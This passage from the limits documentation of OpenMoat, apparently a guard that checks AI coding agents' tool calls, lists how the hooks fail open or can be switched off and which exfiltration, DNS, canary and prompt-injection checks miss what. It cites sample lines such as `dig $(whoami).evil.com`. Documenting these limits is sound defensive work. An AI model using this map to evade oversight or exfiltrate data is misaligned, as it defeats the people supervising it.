  which can be above the project, and runs it with bash before `cmd`. The command and
  `DIR` are checked; the `.envrc`'s code and the variables it sets are not. direnv runs
  only an `.envrc` a person approved with `direnv allow` (by its content), and an agent's
  write of an `.envrc` or `.env` is denied (`secrets-paths`); `direnv allow` itself is
  left to the agent's own prompt, as any program no rule names.
- **rtk's subcommands are read from one release's command table.** `rtk` (Rust Token
  Killer) is read as its command table at commit `d0f0399a` (2026-11-19) says: its own
  file readers as reads, `env` as an environment dump, the ones that run a command as
  that command, and any other name as that program. A subcommand a later rtk adds is read
  as a program of that name until this list knows it. `rtk init` is not read as the
  write of an agent's hook file it makes; where OpenMoat pins that file, the lock then
  finds the change (`kernel-integrity`).

## When an agent skips or changes the check

- **Inside `openmoat run`, tool commands of some agents still receive the relay token.**
  Under Codex, Cursor, GitHub Copilot CLI, Gemini CLI, the Cline CLI and the Antigravity
  CLI, no way was found to tell tool commands from hooks, so a script or a test runner can send the run calls
  the agent never made. Under Claude Code, OpenCode, goose, Hermes Agent, OpenClaw, the
  Continue CLI and pi, tool commands do not receive it; MCP servers those agents start
  themselves may (`openmoat doctor` names the groups, ADR-075 has each agent's limits).
  Where the token is held, calls are decided by the policy as the agent's would be and
  recorded in the run's own sessions only (no other agent, no session from outside the
  run, no MCP ticket, no proxy credential). Read those rows as what was asked from inside
  the run (ADR-070, ADR-071, ADR-075).

- **Some agents run a call when the hook fails.** Claude Code before 2.1.295 runs a
  call unchecked if `openmoat` is missing. `sandbox.strict: true` refuses such an agent's
  calls outside `openmoat run` (`hook-fails-open`, ADR-149; "If the hook fails" below). Codex, Gemini CLI, Qwen Code and Crush block
  it then, because OpenMoat's hook command exits 2 itself when the guard could not run
  or was killed (ADR-109). Codex also skips untrusted
  hooks: after `openmoat init`, open Codex, run `/hooks` and trust both OpenMoat hooks;
  `status` and `doctor` report missing trust and broken legacy entries. Codex, GitHub
  Copilot CLI, Gemini CLI, Qwen Code, Crush, the Cline CLI and (not documented) the
  Antigravity CLI run a call whose hook outlives its time limit. A slow guard never gets
  there: it answers deny on its own at its deadline, 30 s (25 s for Hermes Agent, whose
  plugin limit is 30 s), below every limit the agent was given (ADR-120), whatever the
  decision is stuck on, and records `hook-deadline`. What still runs such a call is a
  guard that cannot answer at all before the limit: its process stopped (a debugger,
  `kill -STOP`, a machine starved for minutes), or killed together with the hook command
  so no tail or plugin reports it. A guard the operating system kills alone (out of
  memory, `SIGKILL`) is a hook that crashed: the first column of the table below says
  what each agent does then. OpenClaw, pi and OpenCode run calls
  unchecked when they do not load OpenMoat's plugin or extension (OpenCode 1 with
  `--pure` or `OPENCODE_PURE`, OpenCode 2 with `-openmoat` in a project's `plugins`, or
  when the plugin fails to load, which each of them logs and goes on; `openmoat status`
  reports such a project). The plugin reports loading, and `openmoat status` says "plugin
  not loaded yet" until it has, and for pi "not protected" once pi ran without it. Hermes
  Agent's gateway, cron and ACP sessions skip the hook when its command is not approved in
  `shell-hooks-allowlist.json` (`openmoat init` approves it), as Hermes does under
  `HERMES_SAFE_MODE=1` or in a profile OpenMoat did not set up, and Hermes runs a call
  unchecked when its own hook dispatcher fails (a Hermes bug, not a failing hook). The
  Cline CLI runs a call when OpenMoat's hook script cannot start (native Windows), prints
  something that is not JSON or is killed after 120 s because the guard could not answer
  at all (a slow guard denies after 30 s), and under `--yolo`, which runs no
  hooks. goose runs calls unchecked when it does not load OpenMoat's plugin
  (`disabledPlugins`, `enabled: false` under `plugins` in `config.yaml`, or a project
  plugin named `openmoat`); `openmoat status` and `doctor` report both, for the directory
  they run in. The Antigravity CLI does not document what happens when a hook fails and
  has no documented setting that blocks then; the weekly real-agent check of 2026-11-12
  saw it block the call when OpenMoat's hook was missing or exited 1 without output, on
  Linux and macOS, but what it does when the hook cannot answer before its time limit or
  prints bad JSON is not known, so OpenMoat assumes the call runs then (a slow guard
  denies after 30 s, before the 600 s limit `openmoat init` writes); `--dangerously-skip-permissions`
  approves its requests unseen, which OpenMoat cannot see, and a `review` under a saved
  `toolPermission: always-proceed` is a deny.

### If the hook fails

What each agent does with a tool call when OpenMoat's hook fails in a way the hook
cannot catch itself (its binary is gone, it is killed, the host's time limit runs out),
or is turned off. The time limit is the one `openmoat init` installs, or OpenMoat's
plugin's own. The guard answers deny on its own at its deadline, below that limit
(ADR-120), so "times out" in the table is a guard that could not answer at all: a slow
one is denied. A guard the operating system kills (out of memory, `SIGKILL`) counts as
one that crashed. "Fails open" means the call runs unchecked in that case; `openmoat doctor`
names such an agent under its row with what to do: update an agent that blocks from a
version and run `openmoat init` again, which then writes the flag; or start it with
`openmoat run`, whose OS sandbox holds the boundary when the hook does not
(`docs/SANDBOX.md`), and add `require.run: full-boundary` to the policy so `openmoat run`
refuses to start without it. Where `openmoat run` has no command for the agent yet (the
Cline CLI, ADR-147; the Continue CLI), the row says so. The "Under `sandbox.strict: true`"
column is what strict mode does with the agent's calls: `openmoat guard` denies every call
of an agent that fails open, outside `openmoat run`, with `hook-fails-open`; for an agent
that fails closed only from a version, unless every copy found reports that version or
later and OpenMoat's entry carries the flag, and a version that cannot be read is a
refusal ([POLICY.md](POLICY.md#97-strict-mode-sandboxstrict), ADR-149). `openmoat doctor
--verbose` lists each agent's state and what holds on this machine.
The weekly latest-agent job runs the real agents with the hook made to fail and fails
when an agent runs a call this table says it blocks (ADR-079). Generated from each host's
`HostSpec::hook_failure` (`OPENMOAT_TEST_UPDATE_DOCS=1 cargo test -p openmoat-hosts --test
docs`); do not edit the table. [PROTECTION.md](PROTECTION.md) puts these facts beside the
rest of each agent's protection on each OS, with the runs that back them.

When a hook is turned off, or an update stops running it, the agent says nothing and
neither does the hook. `openmoat status`, `openmoat doctor` and `openmoat watch` warn
when an agent wrote sessions since its hook, settings or program last changed and no
call of its reached OpenMoat ([USAGE.md](USAGE.md#does-the-agent-still-run-openmoats-hook),
ADR-104). For Claude Code, whose session start reaches OpenMoat, the warning comes at
once when a session that started called a tool OpenMoat's hook covers and none of its
calls arrived within 30 s of the transcript's last write (ADR-109); a resumed session
waits for the general check. The general warning has limits: it comes only after a session is ten minutes old; it
needs the agent's session files, which OpenMoat does not know for goose, Hermes Agent,
Antigravity CLI and Crush (a note there says no call came) nor for Cursor's editor or
the Cline VS Code extension; a session that used no tool looks the same as one whose calls went unchecked,
so the warning says "if they used tools"; sessions synced from another machine count
here though their calls were checked there; and it compares file times with the audit
log's on this machine, so a restored or wrongly dated file can raise it until the next
call.

<!-- generated:hosts-hook-failure -->
| Agent | Hook cannot start, crashes, is killed or exits non-zero | Hook times out | Time limit | Turned off (every call runs unchecked) | Fails open | Under `sandbox.strict: true` | Source |
|---|---|---|---|---|---|---|---|
| Claude Code | blocks the call from 2.1.295 (`openmoat init` asks for it); runs it before | blocks the call from 2.1.295 (`openmoat init` asks for it); runs it before | 600 s | `disableAllHooks: true` in a settings file (a project's included), `--settings '{"disableAllHooks": true}'`, or deleting the entry | before 2.1.295: cannot start, crashes or exits non-zero; times out | every call denied outside `openmoat run` (`hook-fails-open`) unless every copy found is 2.1.295 or later and OpenMoat's entry carries the flag | [1](https://code.claude.com/docs/en/hooks) |
| Codex | blocks the call | blocks the call: OpenMoat's guard answers deny at 30 s, before the agent's limit; runs it only when the guard cannot answer at all (stopped, or killed with the hook command) | 600 s | `[features] hooks = false` in `config.toml` (or `requirements.toml`), turning the hook off in `/hooks`, or a hook Codex has not been told to trust | no | decided as usual | [1](https://learn.chatgpt.com/docs/hooks) [2](https://github.com/openai/codex/blob/rust-v0.166.0/codex-rs/hooks/src/engine/command_runner.rs#L417) |
| Cursor | blocks the call | blocks the call | 600 s | deleting the entry from `hooks.json`, or an entry without `failClosed: true` (`openmoat status` calls that not protected) | no | decided as usual | [1](https://cursor.com/docs/agent/hooks) |
| OpenClaw | blocks the call | blocks the call | 45 s | a Gateway that does not load the plugin (disabled in `openclaw.json`, or a load error, which leaves the Gateway running) | no | decided as usual | [1](https://docs.openclaw.ai/plugins/hooks/reference) |
| GitHub Copilot CLI | blocks the call | blocks the call: OpenMoat's guard answers deny at 30 s, before the agent's limit; runs it only when the guard cannot answer at all (stopped, or killed with the hook command) | 600 s | `disableAllHooks: true` in a hook file or in a repository's `settings.json`, or deleting the hook file | no | decided as usual | [1](https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-hooks-reference) |
| pi | blocks the call | blocks the call | 45 s | `pi --no-extensions`, or an `extensions` entry in pi's or a trusted project's settings that turns the extension off | no | decided as usual | [1](https://github.com/earendil-works/pi/blob/main/packages/coding-agent/docs/extensions.md) |
| Gemini CLI | blocks the call | blocks the call: OpenMoat's guard answers deny at 30 s, before the agent's limit; runs it only when the guard cannot answer at all (stopped, or killed with the hook command) | 600 s | `hooks` turned off in the user's or a project's `settings.json`, or a folder Gemini CLI does not trust (which runs no settings hooks) | no | decided as usual | [1](https://geminicli.com/docs/hooks/reference/) [2](https://github.com/google-gemini/gemini-cli/blob/v0.65.0/packages/core/src/hooks/hookRunner.ts) |
| OpenCode | blocks the call | blocks the call | 45 s | OpenCode 1's `--pure` or `OPENCODE_PURE`, OpenCode 2's `-openmoat` in `plugins` (a project's included), or an error loading the plugin | no | decided as usual | [1](https://opencode.ai/docs/build/plugins/server) |
| Hermes Agent | blocks the call | blocks the call | 30 s | the hook missing from `config.yaml` or from `shell-hooks-allowlist.json` (gateway, cron and ACP sessions), another profile, or `HERMES_SAFE_MODE=1` | no | decided as usual | [1](https://github.com/NousResearch/hermes-agent/blob/v0.22.5/agent/shell_hooks.py) |
| Cline CLI | runs the call | blocks the call: OpenMoat's guard answers deny at 30 s, before the agent's limit; runs it only when the guard cannot answer at all (stopped, or killed with the hook command) | 120 s | `--yolo`, or `--config`, `--hooks-dir` or a moved `CLINE_DIR` OpenMoat did not install into | yes: cannot start, crashes or exits non-zero | every call denied outside `openmoat run` (`hook-fails-open`) | [1](https://github.com/cline/cline/blob/cli-v3.0.74/sdk/packages/core/src/hooks/hook-file-hooks.ts) [2](https://github.com/cline/cline/blob/cli-v3.0.74/sdk/packages/core/src/hooks/subprocess-runner.ts) |
| goose | blocks the call | blocks the call | 60 s | `disabledPlugins` in a `settings.json`, `enabled: false` under `plugins` in `config.yaml`, a project plugin named `openmoat`, or a `hooks.json` goose cannot read | no | decided as usual | [1](https://github.com/aaif-goose/goose/blob/v1.57.0/crates/goose/src/hooks/mod.rs) |
| Antigravity CLI | blocks the call | blocks the call: OpenMoat's guard answers deny at 30 s, before the agent's limit; not documented, assumed to run it only when the guard cannot answer at all (stopped, or killed with the hook command) | 600 s | `enabled: false` on the entry (a project's `.agents/hooks.json` included), or deleting it | no | decided as usual | [1](https://antigravity.google/docs/hooks?tab=cli) [2](https://github.com/crocodile-labs/openmoat/actions/runs/43254846914) |
| Qwen Code | blocks the call | blocks the call: OpenMoat's guard answers deny at 30 s, before the agent's limit; runs it only when the guard cannot answer at all (stopped, or killed with the hook command) | 600 s | `disableAllHooks: true` in a settings file (whether a project's turns the person's hooks off was not verified, so OpenMoat assumes it does), `--safe-mode`, `--bare`, or deleting the entry | no | decided as usual | [1](https://qwenlm.github.io/qwen-code-docs/en/users/features/hooks/) [2](https://github.com/QwenLM/qwen-code/blob/main/packages/core/src/hooks/hookRunner.ts) [3](https://github.com/QwenLM/qwen-code/blob/main/packages/core/src/core/toolHookTriggers.ts) |
| Crush | blocks the call | blocks the call: OpenMoat's guard answers deny at 30 s, before the agent's limit; runs it only when the guard cannot answer at all (stopped, or killed with the hook command) | 600 s | deleting the entry: no setting turns hooks off, and the hooks of every configuration file are appended to one another | no | decided as usual | [1](https://github.com/charmbracelet/crush/blob/main/docs/hooks/README.md) [2](https://github.com/charmbracelet/crush/blob/main/internal/hooks/runner.go) |
| Continue CLI | runs the call | runs the call | 600 s | always: the released Continue CLI fires no hook | yes: cannot start, crashes or exits non-zero; times out | every call denied outside `openmoat run` (`hook-fails-open`) | [1](https://github.com/continuedev/continue/blob/main/extensions/cli/src/hooks/hookRunner.ts) |
<!-- /generated -->
- **Agent settings can turn hooks off.** Codex runs a new or changed hook only once you
  trust it in its `/hooks` view, and settings such as `disableAllHooks` (Claude Code,
  Copilot CLI) or `[features] hooks = false` (Codex) turn hooks off. `openmoat status`
  and `openmoat doctor` report the settings they can see. An agent's write of a
  project's `.codex/config.toml`, `.pi/settings.json` or `opencode.json` that turns the
  hook off is denied (`project-settings`) when OpenMoat knows the content the write
  leaves: a whole-file write, an edit whose text is found in the file as it is, or an
  `apply_patch` that replays on it. A shell command that creates or replaces one of
  those files where the agent would load it (a redirect, `tee`, `cp` or `mv` onto it,
  `sed -i`, in the working directory or at the project root, for an agent OpenMoat is
  set up for) is denied too (`project-settings`): what it leaves cannot be known
  before it runs, so make that change with the agent's file tools or by hand. Reading
  those files, removing them, moving them away and a same-named file elsewhere (a
  template or test fixture) keep their verdict. Any other write of them needs review,
  as every other change there does: an edit or patch that does not replay exactly, a
  tool that sends no content, a shell command that writes a file in a subfolder a later
  session might start in, copies a whole directory over them, names them by a glob or
  a variable it cannot resolve, or is a program OpenMoat cannot read (a script, a
  PowerShell command it does not read in full). An agent that answers reviews on its own (OpenCode 2 `--auto`)
  lets those through, and the next session started there runs without OpenMoat until
  `openmoat status` reports it. A project that comes with such a file (a clone, a
  checkout) is loaded when the session starts: `openmoat run` refuses to start the
  agent over it (ADR-098), but an agent started directly loads it. `openmoat init
  --managed` puts OpenMoat's hook where a project cannot turn it off for Claude Code
  and GitHub Copilot CLI; the other agents have no such place OpenMoat writes.
- **Other hooks run beside OpenMoat's.** A plugin update or a settings edit can add a
  hook command the agent runs at an event OpenMoat never sees, a plugin dropped into an
  agent's plugin folder loads at its next start, and git runs what its configuration
  names (the repository's, yours, the system's) before any hook. OpenMoat records each
  one in the lock (ADR-109, ADR-138) and, while one is new or changed and no person ran
  `openmoat hooks accept`, the default policy's `hooks.foreign: hold` holds the calls of
  the agent that loads it for review (a git program: every agent's commands, the calls
  that can run git), and one whose command the policy denies denies every call. What
  OpenMoat cannot do: stop a program that runs before any call reaches it (a
  `SessionStart` hook, the git an agent runs by itself when a session starts, git in your
  own terminal); see an in-place edit of a plugin deeper than two folders, past its
  64th file, or, on Windows, one that keeps a file's size and modification time (plugins
  are stamped by their files' metadata, not read); read places no spec names
  (OpenCode's npm plugins from `opencode.json`, Hermes Agent's pip plugins, OpenClaw's
  `plugins.load.paths`). A repository whose `.git/config` names a program of its own
  holds commands the first time an agent works there, until you accept it. In a lock
  from before ADR-138, what is found in your own git configuration and the agents'
  plugin folders holds nothing but a denied command until the next `openmoat init` or
  `openmoat hooks accept`. Calls of tools OpenMoat does not check and MCP calls held by
  their own pins are decided before the ledger. The plugin folders it reads:

  <!-- generated:hosts-code-dirs -->
  | Agent | Folder, in its configuration directory | What loads from it | Source |
  |---|---|---|---|
  | Codex | `plugins/cache/*/*/` | plugin (hooks and MCP servers it starts) | [docs](https://developers.openai.com/plugins/build/plugins) |
  | OpenClaw | `npm/projects/` | npm plugin (code the Gateway loads) | [docs](https://docs.openclaw.ai/plugins/dependency-resolution) |
  | OpenClaw | `git/` | git plugin (code the Gateway loads) | [docs](https://docs.openclaw.ai/plugins/dependency-resolution) |
  | GitHub Copilot CLI | `installed-plugins/*/` (OpenMoat's own `openmoat` left out) | plugin (hooks and MCP servers it starts) | [docs](https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-plugin-reference) |
  | pi | `extensions/` | extension (code it loads at start) | [docs](https://github.com/earendil-works/pi/blob/main/packages/coding-agent/docs/extensions.md) |
  | Gemini CLI | `extensions/` (OpenMoat's own `openmoat` left out) | extension (hooks and MCP servers it starts) | [docs](https://geminicli.com/docs/extensions/reference/) |
  | OpenCode | `plugins/` | plugin (code it loads at start) | [docs](https://opencode.ai/docs/plugins/) |
  | OpenCode | `plugin/` | plugin (code it loads at start) | [docs](https://opencode.ai/docs/plugins/) |
  | Hermes Agent | `plugins/` (OpenMoat's own `openmoat` left out) | plugin (Python Hermes Agent loads into its process) | [docs](https://hermes-agent.nousresearch.com/docs/user-guide/features/plugins) |
  | Qwen Code | `extensions/` | extension (MCP servers and code it starts) | [docs](https://qwenlm.github.io/qwen-code-docs/en/users/extension/introduction/) |
  <!-- /generated -->
- **Other plugins share the agent's process.** OpenCode loads other plugins and a
  project's `.opencode/plugins/` at start, with no prompt, and they can change what
  OpenMoat's plugin does; `openmoat status` and `openmoat doctor` warn about a
  project's. A plugin that rewrites a call OpenMoat checked makes that call fail, but
  one can still replace a tool, rename one, or change a shell's directory or
  environment.
- **Some agents can change a call after the check.** Hermes Agent's plugins, another of
  its shell hooks and its tool middleware run in its own process and can rewrite a call's
  arguments after OpenMoat decided; what an `execute_code` script does itself is not
  checked, and its in-session `/yolo` toggle approves a review unseen. A pi extension that
  loads after OpenMoat's can change a call's input. OpenClaw runs the parameters
  OpenMoat decided on, except where another plugin changes them and asks for approval
  itself in one answer: OpenClaw then runs that plugin's change once you approve it.
  In the Cline CLI, another `PreToolUse` hook file or a plugin can rewrite a call's input
  after OpenMoat checked it (`openmoat status` and `doctor` name the ones they find), and
  Cline approves calls on its own by default (`--auto-approve`), so a deferred call
  usually runs.

## Limits of single checks

- **The never-widen check proves the rules, and samples whole calls.** `openmoat
  policy diff --widen`, `policy upgrade`, `trust`, `policy install` and the merge check's
  `diff-widens` prove, when their search finishes, that no subject widens for file, host,
  fetch, environment and MCP rules, that no list of words widens for shell rules (as one
  command and as a whole pipeline), and that no request to a host the old policy's
  `requests:` entries name widens, as the hook and as the proxy hold them (ADR-111,
  ADR-143). Whole calls are checked over the bundled calls, cases made from both
  policies' rules and `--fixtures` files only: how a command line becomes atoms, and what
  a call adds beyond its atoms' rule verdicts (protected folders, session taint and
  labels, staging, requests read from a command known only in part, `executables` pins),
  which depend on the session or the machine when the call is made. A widening there
  that no sample spells is not found. A search that cannot finish (a widening that only a
  `when` condition opens, a pattern of more than 127 words, more than 250 000 states)
  leaves its kind "not proven", with the reason. The output says which kind got which
  check ([POLICY.md §8.3](POLICY.md#83-does-a-change-widen-openmoat-policy-diff---widen-adr-111)).
- **A decoy key's value is caught as written or as the shell joins it.** The `canary`
  check finds a decoy's value in a call or a proxied request in any letter case, also
  split by quotes, backslashes or PowerShell's backticks (`"Open"'Moat…'`), joined from
  quoted strings (`'a'+'b'`), split across variables the line sets (`a=…; b=…; echo
  $a$b`, `$a = '…'`), with letters written as `\xHH` or `\NNN`, and in base64, base64url,
  hex or URL encoding (ADR-144). Not caught: a value split across calls or rebuilt by a
  program before it is sent (`rev`, `tr`, arithmetic), as for brokered secrets. A
  decoy read where the hook does not see it (by a program the agent started, by a sweep
  such as `grep -r` over the home folder) is caught only when its value goes out through
  a checked call or `openmoat proxy`. Inside `openmoat run` the OS sandbox does not deny
  the decoy files themselves; their values are refused at the run's proxy (ADR-106).
- **Sandboxed start depends on your shell's `PATH`.** The shims start an agent in
  `openmoat run` only from a shell that read the line `openmoat init` added (open a new
  one), and only when it is typed by name: a program started by its full path, by an
  editor or by another tool's own lookup starts outside, as before. `openmoat status`
  says which happens in the current shell. A shim starts the program it found at `init`:
  after the agent moves, or its configuration directory changes, run `openmoat init`
  again. An agent that starts itself again from inside its sandbox finds the shim there
  and cannot start, since the sandbox hides OpenMoat's directory; outside a project
  `openmoat run` refuses to start (ADR-106).
- **Other processes' environments are seen through `ps`, `pargs` and `/proc` only.**
  `env-dump` denies `ps` with the BSD `e` modifier or macOS's `-E`, `pargs -e` and reads of
  `/proc/<pid>/environ`. Not seen: FreeBSD's `ps -e`, which prints the environment there
  but means every process on Linux and macOS and stays allowed; options the line does not
  show (`ps $opts`, `ps $(cat f)`); a program or script that reads them through a system
  call (`sysctl` `KERN_PROCARGS2` on macOS, `psutil`); other tools (`gdb -p`, `lldb`). Under
  `openmoat run` the OS keeps the agent from reading other processes' environments
  whatever the command; outside it, the hook's decision is the only check.
- **A glob in a command word is not read as an option.** `gh auth tok*` is matched as
  every word the glob may become (`token`), but a wildcard is never taken to stand for a
  leading `-` or `@`: a file named like an option (`touch -- --no-preserve-root`) that
  `rm -rf *` would hand `rm` as one is not seen as that option, so `rm -rf *` keeps its
  verdict. A glob that starts with the `-` itself (`git push origin -*`) is matched as
  the options it may become.

- **DNS exfiltration is seen in the command line's names only.** A name a resolver or
  client looks up that is built at run time is decided as the domain it ends in
  (`dig $(whoami).evil.com` is denied for an unlisted domain, ADR-102), and a host whose
  labels look like encoded data, or that has eight labels or more below its domain, needs
  review (`hostname-data`, ADR-123). Since ADR-144 a name built from a command's output
  with nothing fixed after it (`dig $(cat host.txt)`, `curl https://$(…)/x`), and a name
  under a top-level domain OpenMoat does not know whose labels carry data (`dig
  <hex>.exfil.zzz`), need review too, from `dig`, `nslookup`, `host`, `drill`, `kdig`,
  `delv`, `resolvectl`, `getent`, `ping`, `traceroute`, `tracepath` and the HTTP clients;
  the machine's own name (`ping $(hostname)`) and a port (`localhost:$(cat .port)`) do
  not. Not seen: a name held in a variable set outside the line (`dig "$DOMAIN"`); a
  lookup made by code that builds the name (`python3 -c` with a computed name, a script, a
  program); data-shaped labels under a domain an allow rule lists. The OS layers decide
  those where they apply. `getent`, `drill`, `kdig`,
  `delv` and `resolvectl` now name hosts as `dig` does, so a lookup of an internal name
  under a known top-level domain (`getent hosts db.corp.internal`) is decided as a
  connection to it and denied unless the policy allows that host.

- **After an upgrade, a policy edit or a move to another project, a long session's
  first calls may be refused.** OpenMoat works out the session's taint from its earlier
  calls again under the new version, policy or project, and a call it cannot decide in
  time is denied (`kernel-error`) rather than judged on part of the session. What it read
  is kept, so each try reads on; the agent's after-call hook (Claude Code, Codex, Gemini CLI,
  GitHub Copilot CLI, the Cline CLI) reads on after a call ran too. A move to another folder of the same project
  starts over only when some of the session's calls were recorded without a working
  directory. `openmoat doctor` lists these denials of the last day
  ([ARCHITECTURE.md, "Session cache"](ARCHITECTURE.md)).

- **Injected input is linked only with Claude Code, Codex, Gemini CLI,
  GitHub Copilot CLI, the Cline CLI and wrapped MCP servers, and only for the same
  request.** Other
  agents report no call output (their
  wrapped MCP servers' results are read by the gateway), and the released Continue CLI
  runs no hook at all. A PowerShell command (every
  Gemini CLI shell command on Windows, the PowerShell tools of Claude Code and the Cline
  CLI) is linked by the hosts and paths its text names, not by its commands, even when
  the PowerShell reader reads it in full (ADR-144). Paths are read in the forms POLICY.md §4.1.2 lists (drive, `~\`,
  `$env:USERPROFILE\`, `%USERPROFILE%\`, `$HOME\`); a UNC path, `${env:USERPROFILE}`,
  another variable, and a host or path built at run time (`"ev" + "il.example"`) are not
  seen. Another spelling of a planted
  address (a percent-encoded one too), a subdomain of a planted URL host, a planted
  command run through a wrapper or written with its program's directory, `./` or `~`, and
  a relative path placed against the directory it was read in are linked; a host by
  another name, a command with its flags re-ordered or other words, and anything the
  model paraphrases, encodes or summarises are not
  ([POLICY.md §4.1.2](POLICY.md#412-injected-input), ADR-113). Data labels (preview,
  ADR-126, ADR-140) follow the source instead of the text, but only where a rule names
  the flow: the default policy names an MCP server's result reaching another server's
  acting tool (`data-flow`), and a secret, private data or untrusted content reaching a
  send with a body, a publish, or (private data) an MCP tool that acts (`data-egress`).
  A plain `GET`, an install, and a push or chat post after a page or an issue are not
  named. A label reaches every later sink that carries the model's words, since the hook
  cannot tell which output a call used; only a publish of files (`git push`, `npm
  publish`) waits for a write after the label, and any write counts, published or not.
  Labels follow a file a labelled session wrote into later sessions on this machine,
  keyed by the file's content; a file written outside every session OpenMoat saw, or
  copied by a program the agent ran, carries none, and a file a shell command wrote keeps
  its labels until a session without labels writes it whole ([POLICY.md §4.7](POLICY.md#47-data-labels-rules-on-where-data-from-a-source-may-go-preview)). Only the output of the shell,
  fetches, searches, MCP resource reads and MCP tools is read (every tool's on Copilot), each kept up to fixed
  bounds, so a page full of decoys can push a planted host out. Fetches, searches and MCP
  calls themselves are not checked against it, and an install without the
  after-call entry (`openmoat init` adds it; Codex runs it once trusted in `/hooks`)
  links nothing
  ([ADR-057](adr/ADR-057-injected-input-and-instruction-files.md)).
- **Sending what a session collected is held by estimates.** A send of a file the session
  packed from files outside the project, any send after it wrote private data into a
  file, and a send with a body after 25 outside reads or 2 outside folders need review
  (`staging-egress`). The two counts are ADR-061's estimates, not measured on real
  sessions: a session that collects 24 files and uploads is not held, and the system's
  own files (`/usr`, `/etc`, …) do not count. A file a `Write` tool fills with private data
  read in an earlier call is not seen as staging (`data-egress` holds a later publish,
  upload or MCP post of it), and only reads that went through OpenMoat's hook count, not
  files a script or program read on its own; a collection spread over sessions is not
  added up
  ([ADR-061](adr/ADR-061-staging-chain.md), [ADR-113](adr/ADR-113-trifecta-staging-and-argument-conditions.md), [ADR-140](adr/ADR-140-data-labels-by-sink-and-across-sessions.md)).
- **The lethal trifecta needs all three parts in one session.** After private data and
  untrusted content, a call that can send data out needs review (`lethal-trifecta`), but
  private data read in one session and sent from another is not a part (`data-egress`
  links it only through a file the first session wrote, ADR-140), `openmoat run`'s
  proxy applies session taint only, and a way out OpenMoat does not know (a program that
  uploads under another name) is not the third part
  ([POLICY.md §4.6](POLICY.md#46-the-lethal-trifecta)).
- **Argument conditions read what the host sends.** A `when:` condition sees an MCP call's
  arguments as the payload carries them: a server that takes recipients from its own state
  or resolves a contact name to an address is not seen, and a key the condition does not
  name holds a negated condition rather than passing it
  ([POLICY.md §2.4](POLICY.md#24-argument-conditions-when)).
- **The container check reads the flags as written.** `container-host` matches the
  options a `docker`, `podman` or `nerdctl` command line shows; another spelling, or the
  same options in a compose file or a script, is not caught by it
  ([POLICY.md §6](POLICY.md#6-the-default-policy-in-one-table)).
- **A command a container runs is not checked as a command on this machine.** A
  `sh -c 'cmd'` handed to a program OpenMoat does not know (`mywrap sh -c 'cmd'`,
  `poetry run bash -lc 'cmd'`) is checked as `cmd`, but not one handed to `docker`,
  `podman`, `nerdctl`, `kubectl` or `oc`: it runs inside the container or pod, where
  `~/.ssh` is not yours. What the container is given of this machine (`--privileged`,
  `-v /:/host`, the Docker socket) is checked by `container-host`; a folder mounted
  some other way is not.
- **The MCP flow check sees servers that go through the gateway, and exact text only.**
  Results of a server that runs neither through `openmoat mcp proxy` nor, for a remote
  HTTP server, through `openmoat mcp remote` (plugin or managed servers, or a remote server
  the agent reaches directly) are not recorded, and text the agent rewrites, encodes, splits or shortens below eight words
  is not found; a tool's own annotations or its name decide whether it writes or sends
  ([ADR-058](adr/ADR-058-mcp-cross-server-flow.md), [ADR-127](adr/ADR-127-remote-mcp-gateway.md)).
- **The card check is narrow and can misfire.** `card-egress` reads only the text a call
  shows: a number in a file (`curl -d @cards.csv`), encoded or split is not seen. A
  contiguous number counts only in a card's context (a card field's value, or beside a
  security code or expiry); a bare id in a URL path, query or search is not a card, but a
  number printed in card groups (`4000 1234 5678 9017`) counts anywhere. `openmoat allow`
  cannot lift a deny: narrow or remove the `card-egress` rule with `openmoat policy edit`
  ([POLICY.md §4.4](POLICY.md#44-personal-data-on-its-way-out)).
- **The pull request check reads added lines, not programs.** It matches the text a
  change adds (and the lockfile lines it removes), offline, without parsing each
  language or looking anything up: a payload built from pieces at run time, a script
  the change does not touch and a package's age or owner are not checked, and a benign
  line can match (set its level in `check_diff.levels`). A finding is a report: it
  holds a merge only where the job is a required status check
  ([MERGE_CHECK.md](MERGE_CHECK.md#limits)).
- **The lockfile check at install reads the file, not the registry.** Before `npm ci`,
  `pnpm install`, `yarn`, `uv sync`, `poetry install`, `pip install -r`, `cargo build` or
  `go mod download`, the guard checks the lockfile or requirements file the tool would
  read with the pull request check's supply-chain rules (`lockfile-install`). It finds a
  look-alike name, and, against the copy the last commit holds, a new install script, a
  new source outside the registry or a changed hash; a package that is malicious under a
  name of its own, its age and its owner are not checked. A file git does not track has
  no committed copy, so every install script in it holds the install and no hash is
  compared. Bun's lockfiles, `Gemfile.lock`, requirements `--hash` values and a file a
  later part of the same command line writes are not read
  ([POLICY.md §4.2.1](POLICY.md#421-the-lockfile-check-at-install)).
- **Provenance notes are local evidence of what the hook saw.** `openmoat provenance`
  knows the writes agent sessions made through calls OpenMoat decided, on the machine
  that made them; a script, an editor or an agent without OpenMoat leaves no record.
  Notes are not signed and can be stripped or left unpushed: a missing note proves
  nothing, a commit with no record is not shown to be a person's, and only the machine
  that wrote a note can verify it; in CI it is a claim
  ([PROVENANCE.md](PROVENANCE.md#limits)).
- **`openmoat serve`'s link reads the audit log while it runs.** Whoever holds the link
  can read every recorded call until the server stops; it stays in the browser's history,
  where it no longer works once the server has stopped. The server is plain HTTP on
  loopback, so a program running as you could read the log file directly anyway; it adds
  nothing for that program, and nothing for another user, a web page or another machine
  without the token ([ADR-066](adr/ADR-066-openmoat-serve.md)).
- **Live audit delivery sends what the log says, masked, and only when calls are made.**
  A sink receives the commands, paths and hosts of every call, with known secrets and
  credential shapes masked; a secret of a shape OpenMoat does not know goes as it was
  recorded. Delivery runs after hook calls and when a person runs `openmoat audit deliver
  flush`, so a machine where no agent runs sends nothing new. A sink that falls more than
  `max_backlog` events behind is told which events it missed, not sent them; they stay in
  the local log. The OTLP bodies follow the specification's JSON encoding and are tested
  against a local test server only, not against a vendor's intake
  ([DELIVERY.md](DELIVERY.md#limits), [ADR-081](adr/ADR-081-live-audit-delivery.md)).

## Snapshots and restore

`openmoat run` takes a snapshot of the project's files before the agent starts and after it
exits, and `openmoat restore` puts them back ([USAGE.md](USAGE.md#put-the-projects-files-back),
[ADR-085](adr/ADR-085-workspace-snapshot-and-restore.md)). A snapshot does not cover:

- **Anything outside the project's files.** Network sends, `git push`, database writes,
  package registries, files outside the project and changes to your home directory are
  not undone.
- **Files a snapshot leaves out.** What the project's `.gitignore` files and
  `.git/info/exclude` ignore (`node_modules/`, build output; your global git excludes
